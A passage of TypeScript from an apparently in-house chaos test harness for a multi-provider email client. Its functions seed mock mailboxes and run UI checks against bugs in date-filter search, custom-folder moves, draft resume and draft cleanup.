      `To: Partner Contact <partner-${tag}@example.test>`,
      `Subject: Re: ${token}`,
      `Date: ${new Date(ts - 10_000).toUTCString()}`,
      `Message-ID: ${replyMsgId}`,
      `In-Reply-To: ${recvMsgId}`,
      `References: ${recvMsgId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 113 sent reply for ${token}.`,
    ].join("\r\n");

    return { receivedRaw, sentReplyRaw };
  };

  const uiTargets: Array<{
    accountId: string;
    providerKind: "msgraph" | "ews";
    email: string;
    archiveSubjectToken: string;
    trashSubjectToken: string;
  }> = [];

  for (const mb of targets) {
    const kind = mb.providerKind as "msgraph" | "ews";
    const archiveToken = `[W113-${kind.toUpperCase()}-ArchiveUndo-${ts}]`;
    const trashToken = `[W113-${kind.toUpperCase()}-TrashUndo-${ts}]`;

    for (const [label, token] of [
      ["archive", archiveToken],
      ["trash", trashToken],
    ] as const) {
      const pair = makeRepliedPair(mb.email, `${kind}-${label}`, token);
      await safeAttack("wave113-inject", mb.accountId, `${kind}-inject-replied-${label}`, async () => {
        await adminFault(ep.adminUrl, "/fault/inject-replied-thread", {
          providerKind: kind,
          email: mb.email,
          receivedRawBase64: Buffer.from(pair.receivedRaw, "utf8").toString("base64"),
          sentReplyRawBase64: Buffer.from(pair.sentReplyRaw, "utf8").toString("base64"),
        });
        return token;
      });
    }

    uiTargets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      archiveSubjectToken: archiveToken,
      trashSubjectToken: trashToken,
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_000));

  await safeAttack(
    "wave113-exchange-replied-thread-undo",
    targets.map((t) => t.accountId).join("+"),
    "ui-exchange-replied-thread-undo",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          accountId: string;
          providerKind: "msgraph" | "ews";
          action: "archive" | "trash";
          subjectToken: string;
          setupLabelsBeforeAction: string[];
          setupMessageCount: number;
          actionClicked: boolean;
          undoClicked: boolean;
          labelsAfterUndo: string[];
        }>;
      }>(ep.adminUrl, "/fault/ui-wave113-exchange-replied-thread-undo", {
        targets: uiTargets,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave113-exchange-replied-thread-undo", uiRes);

      const summary = uiRes.cases
        .map(
          (c) =>
            `${c.providerKind}/${c.action}(setup=[${c.setupLabelsBeforeAction.join(",")}],msgs=${c.setupMessageCount},clicked=${c.actionClicked},undo=${c.undoClicked},post=[${c.labelsAfterUndo.join(",")}])`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );

  // Trigger a settle sync so remote Exchange folder moves reconcile back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));
}

/**
 * Wave 114: Live UI Search `before:` / `after:` Date Operators, Built-in
 * `"Starred This Week"` Smart Folder (`is:starred after:__LAST_7_DAYS__`),
 * and Unified Mailbox `"Search all accounts"` Date-Filter Verification.
 *
 * Audits `src/services/search/searchParser.ts:27-38` (`parseDateToTimestamp()`)
 * and `src/services/search/searchQueryBuilder.ts:145-157` (`buildSearchQuery()`):
 * All providers store `messages.date` in SQLite as Unix MILLISECONDS (~1.77e12),
 * while `parseDateToTimestamp()` returns Unix SECONDS (`Math.floor(date.getTime() / 1000)`).
 * Comparing `m.date < parsed.before` (ms < sec) is always false (0 results), and
 * `m.date > parsed.after` (ms > sec) is always true (leaks 45-day-old emails into
 * `after:` search, `"Starred This Week"` smart folder list + unread badge, and
 * Unified Mailbox search).
 */
async function runWave114UiDateFilterSearchAndSmartFolder(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 114: Search before:/after: & Smart Folder Date-Filter Seconds-vs-Milliseconds Mismatch ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const targets = [gmailMb, imapMb, graphMb].filter((m): m is NonNullable<typeof m> => Boolean(m));
  if (targets.length === 0) return;

  const ts = Date.now();
  const wavePrefix = `W114DATE${ts}`;
  const cutoffD = new Date(ts - 14 * 86_400_000);
  const yyyy = cutoffD.getFullYear();
  const mm = String(cutoffD.getMonth() + 1).padStart(2, "0");
  const dd = String(cutoffD.getDate()).padStart(2, "0");
  const cutoffDate = `${yyyy}-${mm}-${dd}`;
  const cutoffMs = new Date(yyyy, cutoffD.getMonth(), cutoffD.getDate()).getTime();

  const uiTargets: Array<{
    accountId: string;
    providerKind: "gmail" | "imap" | "msgraph";
    email: string;
    accountTag: string;
    oldSubject: string;
    newSubject: string;
  }> = [];

  for (const mb of targets) {
    const kind = mb.providerKind as "gmail" | "imap" | "msgraph";
    const accountTag = `${wavePrefix}${kind.toUpperCase()}`;
    const oldSubject = `OldStarred45d ${accountTag} Report`;
    const newSubject = `NewStarred1d ${accountTag} Report`;

    await safeAttack("wave114-inject-old", mb.accountId, `${kind}-inject-old-45d`, async () => {
      await adminFault(ep.adminUrl, "/fault/deliver-dated-wave114", {
        providerKind: kind,
        email: mb.email,
        subject: oldSubject,
        textBody: `Wave 114 historical starred email (45 days old) for ${accountTag}.`,
        from: `Archive Reporter <archive-${kind}@wave114.test>`,
        ageDays: 45,
        isStarred: true,
      });
      return oldSubject;
    });

    await safeAttack("wave114-inject-new", mb.accountId, `${kind}-inject-new-1d`, async () => {
      await adminFault(ep.adminUrl, "/fault/deliver-dated-wave114", {
        providerKind: kind,
        email: mb.email,
        subject: newSubject,
        textBody: `Wave 114 recent starred email (1 day old) for ${accountTag}.`,
        from: `Recent Reporter <recent-${kind}@wave114.test>`,
        ageDays: 1,
        isStarred: true,
      });
      return newSubject;
    });

    uiTargets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      accountTag,
      oldSubject,
      newSubject,
    });
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_000));

  await safeAttack(
    "wave114-date-filter-search-and-smart-folder",
    targets.map((t) => t.accountId).join("+"),
    "ui-date-filter-search-and-smart-folder",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        wavePrefix: string;
        cutoffDate: string;
        cases: Array<{
          providerKind: string;
          controlOldVisible: boolean;
          controlNewVisible: boolean;
          beforeOldVisible: boolean;
          beforeNewVisible: boolean;
          afterOldVisible: boolean;
          afterNewVisible: boolean;
          sfOldVisible: boolean;
          sfNewVisible: boolean;
          sfBadgeObserved: number | null;
          expectedRecentStarredUnreadCount: number;
        }>;
        unifiedTested: boolean;
        unifiedControlOldCount: number;
        unifiedControlNewCount: number;
        unifiedBeforeOldCount: number;
        unifiedBeforeNewCount: number;
        unifiedAfterOldCount: number;
        unifiedAfterNewCount: number;
      }>(ep.adminUrl, "/fault/ui-wave114-date-filter-search", {
        wavePrefix,
        cutoffDate,
        cutoffMs,
        targets: uiTargets,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave114-date-filter-search", uiRes);

      const summary = uiRes.cases
        .map(
          (c) =>
            `${c.providerKind}(ctrl=${c.controlOldVisible}/${c.controlNewVisible},before=${c.beforeOldVisible}/${c.beforeNewVisible},after=${c.afterOldVisible}/${c.afterNewVisible},sf=${c.sfOldVisible}/${c.sfNewVisible},badge=${c.sfBadgeObserved}/exp=${c.expectedRecentStarredUnreadCount})`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary} unified(tested=${uiRes.unifiedTested},ctrl=${uiRes.unifiedControlOldCount}/${uiRes.unifiedControlNewCount},before=${uiRes.unifiedBeforeOldCount}/${uiRes.unifiedBeforeNewCount},after=${uiRes.unifiedAfterOldCount}/${uiRes.unifiedAfterNewCount})`;
    },
  );
}

/**
 * Wave 115: Live UI `MoveToFolderDialog` ("Move to folder") Custom-Folder-to-Custom-Folder
 * & Custom-Folder-to-Inbox Ghost-Label / Failed-Move Corruption across all 5 providers
 * (Gmail, IMAP, Proton, MS Graph, EWS).
 *
 * Targets:
 *  - `src/components/email/MoveToFolderDialog.tsx:223-278`: moving a thread from Custom Folder A
 *    to Custom Folder B (or back to Inbox) only removes `INBOX`/`TRASH`/`SPAM` and NEVER removes
 *    the source custom folder/label `folderA`, despite optimistically removing the thread from
 *    the current list and showing a "Moved to ..." toast.
 *  - `src/services/emailActions.ts:349-417`: `applyLocalDbUpdate("addLabel")` (Gmail/MSGraph/EWS)
 *    never removes `folderA` from SQLite `thread_labels` (causing immediate local vs remote
 *    divergence on single-folder Exchange servers), and `applyLocalDbUpdate("moveToFolder")`
 *    (IMAP/Proton) only deletes `INBOX`/`TRASH`/`SPAM`/`SNOOZED`/`archive`.
 *  - `src/services/email/imapSmtpProvider.ts:482-523`: `moveToFolder()` only strips
 *    `INBOX`/`TRASH`/`SPAM`/`SNOOZED`/`archive`, persisting dual `[folderA, folderB]` /
 *    `[folderA, INBOX]` into SQLite and the remote CRDT sidecar.
 */
async function runWave115UiCustomFolderMoveGhostLabels(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 115: MoveToFolderDialog Custom-Folder -> Custom-Folder & Inbox Ghost-Label Corruption ===");
  const ep = manifest.endpoints;
  const providerKinds = ["gmail", "imap", "proton", "msgraph", "ews"] as const;
  const targets: Array<{
    accountId: string;
    providerKind: (typeof providerKinds)[number];
    email: string;
    folderAName: string;
    folderBName: string;
    folderAServerId: string;
    folderBServerId: string;
    subjectToFolderB: string;
    subjectToInbox: string;
  }> = [];

  const ts = Date.now();
  const short = String(ts).slice(-5);

  const makeRaw = (from: string, to: string, subject: string, messageId: string, body: string): string =>
    [
      `From: ${from}`,
      `To: ${to}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: ${messageId}`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      body,
    ].join("\r\n");

  for (const kind of providerKinds) {
    const mb = manifest.mailboxes.find((m) => m.providerKind === kind);
    if (!mb) continue;

    const folderAName = `W115Src${kind}${short}`;
    const folderBName = `W115Dst${kind}${short}`;
    const subjectToFolderB = `[W115-${kind.toUpperCase()}-ToFolderB-${ts}]`;
    const subjectToInbox = `[W115-${kind.toUpperCase()}-ToInbox-${ts}]`;
    const subjectSentinelB = `[W115-${kind.toUpperCase()}-SentinelB-${ts}]`;

    let folderAServerId = "";
    let folderBServerId = "";

    await safeAttack("wave115-setup", mb.accountId, `${kind}-setup-custom-folders`, async () => {
      const rawToFolderB = makeRaw(
        `Wave115 Src Sender <w115-src-${kind}-${ts}@example.test>`,
        mb.email,
        subjectToFolderB,
        `<w115-to-b-${kind}-${ts}@example.test>`,
        `Wave 115 custom-folder -> custom-folder move probe for ${kind}.`,
      );
      const rawToInbox = makeRaw(
        `Wave115 Inbox Sender <w115-inbox-${kind}-${ts}@example.test>`,
        mb.email,
        subjectToInbox,
        `<w115-to-inbox-${kind}-${ts}@example.test>`,
        `Wave 115 custom-folder -> Inbox move probe for ${kind}.`,
      );
      const rawSentinelB = makeRaw(
        `Wave115 Dest Sentinel <w115-sentinel-${kind}-${ts}@example.test>`,
        mb.email,
        subjectSentinelB,
        `<w115-sentinel-b-${kind}-${ts}@example.test>`,
        `Wave 115 destination folder sentinel for ${kind}.`,
      );
      const res = await adminFaultJson<{
        ok: boolean;
        folderAServerId?: string;
        folderBServerId?: string;
        error?: string;
      }>(ep.adminUrl, "/fault/setup-custom-folders-wave115", {
        providerKind: kind,
        email: mb.email,
        folderAName,
        folderBName,
        rawToFolderBBase64: Buffer.from(rawToFolderB, "utf8").toString("base64"),
        rawToInboxBase64: Buffer.from(rawToInbox, "utf8").toString("base64"),
        rawSentinelBBase64: Buffer.from(rawSentinelB, "utf8").toString("base64"),
      });
      if (!res.ok) throw new Error(`wave115 setup failed for ${kind}: ${res.error ?? "unknown"}`);
      folderAServerId = res.folderAServerId ?? "";
      folderBServerId = res.folderBServerId ?? "";
      return `${folderAName}=${folderAServerId}, ${folderBName}=${folderBServerId}`;
    });

    targets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      folderAName,
      folderBName,
      folderAServerId,
      folderBServerId,
      subjectToFolderB,
      subjectToInbox,
    });
  }

  if (targets.length === 0) return;

  // Sync so both custom folders and both Folder A threads land in SQLite + Sidebar
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));

  await safeAttack(
    "wave115-custom-folder-move",
    targets.map((t) => t.accountId).join("+"),
    "ui-wave115-custom-folder-move",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          providerKind: string;
          folderALabelId: string | null;
          folderBLabelId: string | null;
          toFolderBLabelsImmediate: string[];
          toInboxLabelsImmediate: string[];
          uiFolderAOpenedAfterMove: boolean;
          uiFolderAStillShowsToFolderB: boolean;
          uiFolderAStillShowsToInbox: boolean;
          caseError?: string | null;
        }>;
      }>(ep.adminUrl, "/fault/ui-wave115-custom-folder-move", { targets });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave115-custom-folder-move", uiRes);

      const summary = (uiRes.cases ?? [])
        .map(
          (c) =>
            `${c.providerKind}(toB=[${c.toFolderBLabelsImmediate.join(",")}],toInbox=[${c.toInboxLabelsImmediate.join(",")}],uiA=${c.uiFolderAOpenedAfterMove ? `${c.uiFolderAStillShowsToFolderB}/${c.uiFolderAStillShowsToInbox}` : "skip"}${c.caseError ? `,err=${c.caseError}` : ""})`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );

  // Settle sync so post-sync SQLite + server state are verified by the oracle
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));
}

/**
 * Wave 116: Live UI Draft Resume (`openThreadDraft`) Attachment Loss, Quoted-Comma Recipient
 * Corruption, and Reply Threading Header Loss across all 5 providers (`gmail`, `imap`, `proton`,
 * `msgraph`, `ews`).
 *
 * For each provider:
 * - Seeds Draft A in Drafts with an attachment (`wave116-draft-contract.txt`) and RFC 5322
 *   quoted-comma display names (`"Doe, Jane" <jane.doe@wave116.test>`, `"Smith, Bob" <bob.smith@wave116.test>`).
 * - Seeds a Parent Inbox message (`Message-ID: <wave116-parent-...@wave116.test>`) and a Reply
 *   Draft B in Drafts with `In-Reply-To`/`References` pointing at Parent and an attachment
 *   (`wave116-reply-spec.txt`).
 * - Opens Draft A via Drafts view (`openThreadDraft`), asserts attachment + recipient chips in
 *   Composer, edits body, and clicks Save & Close (`updateDraft` -> verifies server draft preserves
 *   attachment).
 * - Opens Draft B via Drafts view (`openThreadDraft`), asserts attachment in Composer, and clicks
 *   Send (verifies transmitted MIME preserves attachment + `In-Reply-To` + `References`).
 */
async function runWave116UiDraftResumeAttachmentAndThreadingFidelity(
  manifest: ChaosManifest,
): Promise<void> {
  const ep = manifest.endpoints;
  const runId = Date.now().toString(36);
  const providerOrder: Array<"gmail" | "imap" | "proton" | "msgraph" | "ews"> = [
    "gmail",
    "imap",
    "proton",
    "msgraph",
    "ews",
  ];

  const targets: Array<{
    accountId: string;
    providerKind: "gmail" | "imap" | "proton" | "msgraph" | "ews";
    email: string;
    draftASubject: string;
    draftAAttachmentName: string;
    draftAAttachmentPayload: string;
    editedBodyToken: string;
    draftBSubject: string;
    draftBAttachmentName: string;
    draftBAttachmentPayload: string;
    draftBBodyToken: string;
    parentMessageId: string;
  }> = [];

  for (const kind of providerOrder) {
    const mb = manifest.mailboxes.find((m) => m.providerKind === kind);
    if (!mb) continue;

    const draftASubject = `Wave116 DraftA ${kind} ${runId}`;
    const draftAAttachmentName = `wave116-contract-${kind}.txt`;
    const draftAAttachmentPayload = `WAVE116-DRAFTA-PAYLOAD-${kind}-${runId}`;
    const editedBodyToken = `WAVE116_EDIT_${kind}_${runId}`;

    const parentSubject = `Wave116 Q3 Review ${kind} ${runId}`;
    const parentMessageId = `<wave116-parent-${kind}-${runId}@wave116.test>`;
    const draftBSubject = `Re: ${parentSubject}`;
    const draftBAttachmentName = `wave116-reply-spec-${kind}.txt`;
    const draftBAttachmentPayload = `WAVE116-DRAFTB-PAYLOAD-${kind}-${runId}`;
    const draftBBodyToken = `WAVE116_REPLY_${kind}_${runId}`;

    const draftARaw = buildMimeMessage({
      from: mb.email,
      to: ['"Doe, Jane" <jane.doe@wave116.test>'],
      cc: ['"Smith, Bob" <bob.smith@wave116.test>'],
      subject: draftASubject,
      textBody: `Wave116 standalone draft initial body ${runId}.`,
      htmlBody: `<p>Wave116 standalone draft initial body ${runId}.</p>`,
      attachments: [
        {
          filename: draftAAttachmentName,
          contentType: "text/plain",
          content: Buffer.from(draftAAttachmentPayload, "utf8"),
        },
      ],
    });

    const parentRaw = buildMimeMessage({
      from: "External Partner <partner@wave116.test>",
      to: [mb.email],
      subject: parentSubject,
      messageId: parentMessageId,
      textBody: `Please review the Q3 numbers before Friday (${runId}).`,
      htmlBody: `<p>Please review the Q3 numbers before Friday (${runId}).</p>`,
    });

    const draftBRaw = buildMimeMessage({
      from: mb.email,
      to: ["partner@wave116.test"],
      subject: draftBSubject,
      inReplyTo: parentMessageId,
      references: [parentMessageId],
      textBody: `Wave116 reply token ${draftBBodyToken} ready for signoff.`,
      htmlBody: `<p>Wave116 reply token ${draftBBodyToken} ready for signoff.</p>`,
      attachments: [
        {
          filename: draftBAttachmentName,
          contentType: "text/plain",
          content: Buffer.from(draftBAttachmentPayload, "utf8"),
        },
      ],
    });

    await safeAttack("wave116-draft-resume", mb.accountId, "setup-drafts-with-attachments", async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        gmailParentThreadId?: string;
        error?: string;
      }>(ep.adminUrl, "/fault/setup-draft-resume-wave116", {
        providerKind: kind,
        email: mb.email,
        draftARawBase64: draftARaw.toString("base64"),
        parentRawBase64: parentRaw.toString("base64"),
        draftBRawBase64: draftBRaw.toString("base64"),
      });
      if (!res.ok) throw new Error(`wave116 setup failed for ${kind}: ${res.error ?? "unknown"}`);

      if (kind === "gmail") {
        const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
        const createA = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ message: { raw: toBase64Url(draftARaw) } }),
        });
        if (!createA.ok) throw new Error(`Gmail Draft A create failed: ${createA.status}`);

        const createB = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({
            message: {
              raw: toBase64Url(draftBRaw),
              ...(res.gmailParentThreadId ? { threadId: res.gmailParentThreadId } : {}),
            },
          }),
        });
        if (!createB.ok) throw new Error(`Gmail Draft B create failed: ${createB.status}`);
      }
      return `draftA=${draftASubject} draftB=${draftBSubject}`;
    });

    targets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      draftASubject,
      draftAAttachmentName,
      draftAAttachmentPayload,
      editedBodyToken,
      draftBSubject,
      draftBAttachmentName,
      draftBAttachmentPayload,
      draftBBodyToken,
      parentMessageId,
    });
  }

  if (targets.length === 0) return;

  // Sync so both drafts, attachments, and parent Inbox message land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));

  await safeAttack(
    "wave116-draft-resume",
    targets.map((t) => t.accountId).join("+"),
    "ui-wave116-draft-resume-fidelity",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          providerKind: string;
          sqliteDraftAAttachments: string[];
          composerDraftAAttachments: string[];
          composerDraftABogusChips: string[];
          sqliteDraftBAttachments: string[];
          composerDraftBAttachments: string[];
          draftAEditSaved: boolean;
          draftBSendClicked: boolean;
          caseError?: string | null;
        }>;
      }>(ep.adminUrl, "/fault/ui-wave116-draft-resume-fidelity", { targets });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave116-draft-resume-fidelity", uiRes);

      const summary = (uiRes.cases ?? [])
        .map(
          (c) =>
            `${c.providerKind}(attA:${c.sqliteDraftAAttachments.length}->${c.composerDraftAAttachments.length},bogusChips:${c.composerDraftABogusChips.length},attB:${c.sqliteDraftBAttachments.length}->${c.composerDraftBAttachments.length},savedA:${c.draftAEditSaved},sentB:${c.draftBSendClicked}${c.caseError ? `,err=${c.caseError}` : ""})`,
        )
        .join(" ");
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}`;
    },
  );

  // Settle sync before final server & oracle verification
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_000));
}

/**
 * Wave 117: Live UI Resumed Draft Send/Schedule Zombie Cleanup & Scheduled-Send Undo Quote Duplication
 * across all 5 providers (`gmail`, `imap`, `proton`, `msgraph`, `ews`).
 *
 * Targets three concrete bugs in `src/components/composer/Composer.tsx`:
 * 1. `Composer.tsx:644-647` (`handleSend`): only calls `deleteDraftAction()` (remote delete),
 *    never calling `deleteStoredDraft()` or dispatching `draft-count-changed` / `suitemail-sync-done`.
 *    Leaves sent standalone & reply drafts as zombies in SQLite, Drafts UI, and Sidebar badge
 *    (and on IMAP/Proton, `imapSmtpProvider.ts:635-690` pushes stale `DRAFT` to CRDT sidecar).
 * 2. `Composer.tsx:784-790` (`handleSchedule`): only calls `deleteDraftAction()`, likewise
 *    leaving scheduled resumed drafts as zombies in SQLite, Drafts UI, and Sidebar badge.
 * 3. `Composer.tsx:709, 809-810` + `ScheduledSendToast.tsx:46-60`: `handleSchedule` saves
 *    `bodyHtml: getFullHtml()` (which already appends `quotedHtml`) AND `quotedHtml: state.quotedHtml`,
 *    duplicating the quoted email into the editor body and outgoing MIME upon clicking Undo.
 */
async function runWave117UiResumedDraftCleanupAndSchedUndo(
  manifest: ChaosManifest,
): Promise<void> {
  const ep = manifest.endpoints;
  const runId = Date.now().toString(36);
  const providerOrder: Array<"gmail" | "imap" | "proton" | "msgraph" | "ews"> = [
    "gmail",
    "imap",
    "proton",
    "msgraph",
    "ews",
  ];
  const schedUndoAuthoredToken = `WAVE117_SCHED_UNDO_BODY_${runId}`;

  const targets: Array<{
    accountId: string;
    providerKind: "gmail" | "imap" | "proton" | "msgraph" | "ews";
    email: string;
    draftASubject: string;
    draftABodyToken: string;
    draftBSubject: string;
    draftBBodyToken: string;
    parentSubject: string;
    parentQuoteToken: string;
    draftCSubject: string;
    draftCBodyToken: string;
    schedUndoSubject?: string;
    schedUndoQuoteToken?: string;
  }> = [];

  for (const kind of providerOrder) {
    const mb = manifest.mailboxes.find((m) => m.providerKind === kind);
    if (!mb) continue;

    const draftASubject = `Wave117 StandaloneSend ${kind} ${runId}`;
    const draftABodyToken = `WAVE117_SEND_A_${kind}_${runId}`;

    const parentSubject = `Wave117 ReplyThread ${kind} ${runId}`;
    const parentMessageId = `<wave117-parent-${kind}-${runId}@wave117.test>`;
    const parentQuoteToken = `WAVE117_QUOTE_${kind}_${runId}`;
    const draftBSubject = `Re: ${parentSubject}`;
    const draftBBodyToken = `WAVE117_SEND_B_${kind}_${runId}`;

    const draftCSubject = `Wave117 StandaloneSched ${kind} ${runId}`;
    const draftCBodyToken = `WAVE117_SCHED_C_${kind}_${runId}`;

    const schedUndoSubject = kind === "gmail" ? `Wave117 SchedUndoQuote ${runId}` : undefined;
    const schedUndoQuoteToken = kind === "gmail" ? `WAVE117_SCHED_QUOTE_${runId}` : undefined;
    const schedUndoRaw =
      kind === "gmail" && schedUndoSubject && schedUndoQuoteToken
        ? buildMimeMessage({
            from: "Partner Contact <partner-sched@wave117.test>",
            to: [mb.email],
            subject: schedUndoSubject,
            messageId: `<wave117-sched-parent-${runId}@wave117.test>`,
            textBody: `Clean inbox partner email quote marker ${schedUndoQuoteToken}.`,
            htmlBody: `<p>Clean inbox partner email quote marker ${schedUndoQuoteToken}.</p>`,
          })
        : null;

    const draftARaw = buildMimeMessage({
      from: mb.email,
      to: ["standalone-dest@wave117.test"],
      subject: draftASubject,
      textBody: `Wave117 standalone draft to send: ${draftABodyToken}.`,
      htmlBody: `<p>Wave117 standalone draft to send: ${draftABodyToken}.</p>`,
    });

    const parentRaw = buildMimeMessage({
      from: "Partner Contact <partner@wave117.test>",
      to: [mb.email],
      subject: parentSubject,
      messageId: parentMessageId,
      textBody: `Original partner message quote marker ${parentQuoteToken}.`,
      htmlBody: `<p>Original partner message quote marker ${parentQuoteToken}.</p>`,
    });

    const draftBRaw = buildMimeMessage({
      from: mb.email,
      to: ["partner@wave117.test"],
      subject: draftBSubject,
      inReplyTo: parentMessageId,
      references: [parentMessageId],
      textBody: `Wave117 reply draft to send: ${draftBBodyToken}.`,
      htmlBody: `<p>Wave117 reply draft to send: ${draftBBodyToken}.</p>`,
    });

    const draftCRaw = buildMimeMessage({
      from: mb.email,
      to: ["sched-dest@wave117.test"],
      subject: draftCSubject,
      textBody: `Wave117 standalone draft to schedule: ${draftCBodyToken}.`,
      htmlBody: `<p>Wave117 standalone draft to schedule: ${draftCBodyToken}.</p>`,
    });

    await safeAttack("wave117-draft-cleanup", mb.accountId, "setup-resumed-drafts", async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        gmailParentThreadId?: string;
        error?: string;
      }>(ep.adminUrl, "/fault/setup-draft-cleanup-wave117", {
        providerKind: kind,
        email: mb.email,
        draftARawBase64: draftARaw.toString("base64"),
        parentRawBase64: parentRaw.toString("base64"),
        draftBRawBase64: draftBRaw.toString("base64"),
        draftCRawBase64: draftCRaw.toString("base64"),
        ...(schedUndoRaw ? { schedUndoRawBase64: schedUndoRaw.toString("base64") } : {}),
      });
      if (!res.ok) throw new Error(`wave117 setup failed for ${kind}: ${res.error ?? "unknown"}`);

      if (kind === "gmail") {
        const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
        const createA = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ message: { raw: toBase64Url(draftARaw) } }),
        });
        if (!createA.ok) throw new Error(`Gmail Draft A create failed: ${createA.status}`);

        const createB = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({
            message: {
              raw: toBase64Url(draftBRaw),
              ...(res.gmailParentThreadId ? { threadId: res.gmailParentThreadId } : {}),
            },
          }),
        });
        if (!createB.ok) throw new Error(`Gmail Draft B create failed: ${createB.status}`);

        const createC = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify({ message: { raw: toBase64Url(draftCRaw) } }),
        });
        if (!createC.ok) throw new Error(`Gmail Draft C create failed: ${createC.status}`);
      }
      return `draftA=${draftASubject} draftB=${draftBSubject} draftC=${draftCSubject}`;
    });

    targets.push({
      accountId: mb.accountId,
      providerKind: kind,
      email: mb.email,
      draftASubject,
      draftABodyToken,
      draftBSubject,
      draftBBodyToken,
      parentSubject,
      parentQuoteToken,
      draftCSubject,
      draftCBodyToken,
      ...(schedUndoSubject ? { schedUndoSubject } : {}),
      ...(schedUndoQuoteToken ? { schedUndoQuoteToken } : {}),
    });
  }

  if (targets.length === 0) return;

  // Sync so all seeded drafts + parent Inbox messages land in SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));

  await safeAttack(
    "wave117-draft-cleanup",
    targets.map((t) => t.accountId).join("+"),
    "ui-wave117-resumed-draft-cleanup",
    async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string | null;
        cases: Array<{
          providerKind: string;
          draftAStillHasDraftLabel: boolean;
          draftAStillVisibleInDraftsUi: boolean;
          draftBStillHasDraftLabel: boolean;
          draftBStillVisibleInDraftsUi: boolean;
          draftCStillHasDraftLabel: boolean;
          draftCStillVisibleInDraftsUi: boolean;
          sidebarDraftsBadgeBefore: number;
          sidebarDraftsBadgeAfterSchedC: number;
          caseError?: string | null;
        }>;
        schedUndoQuote?: {
          editorContainsQuoteAfterUndo?: boolean;
          sentAfterUndo?: boolean;
          error?: string | null;
        } | null;
      }>(ep.adminUrl, "/fault/ui-wave117-resumed-draft-cleanup", {
        targets,
        schedUndoAuthoredToken,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-wave117-resumed-draft-cleanup", uiRes);

      const summary = (uiRes.cases ?? [])
        .map(
          (c) =>
            `${c.providerKind}(zombieA:${c.draftAStillHasDraftLabel}/${c.draftAStillVisibleInDraftsUi},zombieB:${c.draftBStillHasDraftLabel}/${c.draftBStillVisibleInDraftsUi},zombieC:${c.draftCStillHasDraftLabel}/${c.draftCStillVisibleInDraftsUi},badge:${c.sidebarDraftsBadgeBefore}->${c.sidebarDraftsBadgeAfterSchedC}${c.caseError ? `,err=${c.caseError}` : ""})`,
        )
        .join(" ");
      const suSummary = uiRes.schedUndoQuote
        ? ` schedUndoQuote(bakedInEditor=${uiRes.schedUndoQuote.editorContainsQuoteAfterUndo},sent=${uiRes.schedUndoQuote.sentAfterUndo}${uiRes.schedUndoQuote.error ? `,err=${uiRes.schedUndoQuote.error}` : ""})`
        : "";
      return `ok=${uiRes.ok} err=${uiRes.error ?? ""} ${summary}${suSummary}`;
    },
  );

  // Settle sync before final server + post-sync SQLite verification (checks CRDT ghost DRAFT persistence)
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4_500));
}

/**
 * Wave 118: Client-Side Filter Action Fidelity across all 5 providers
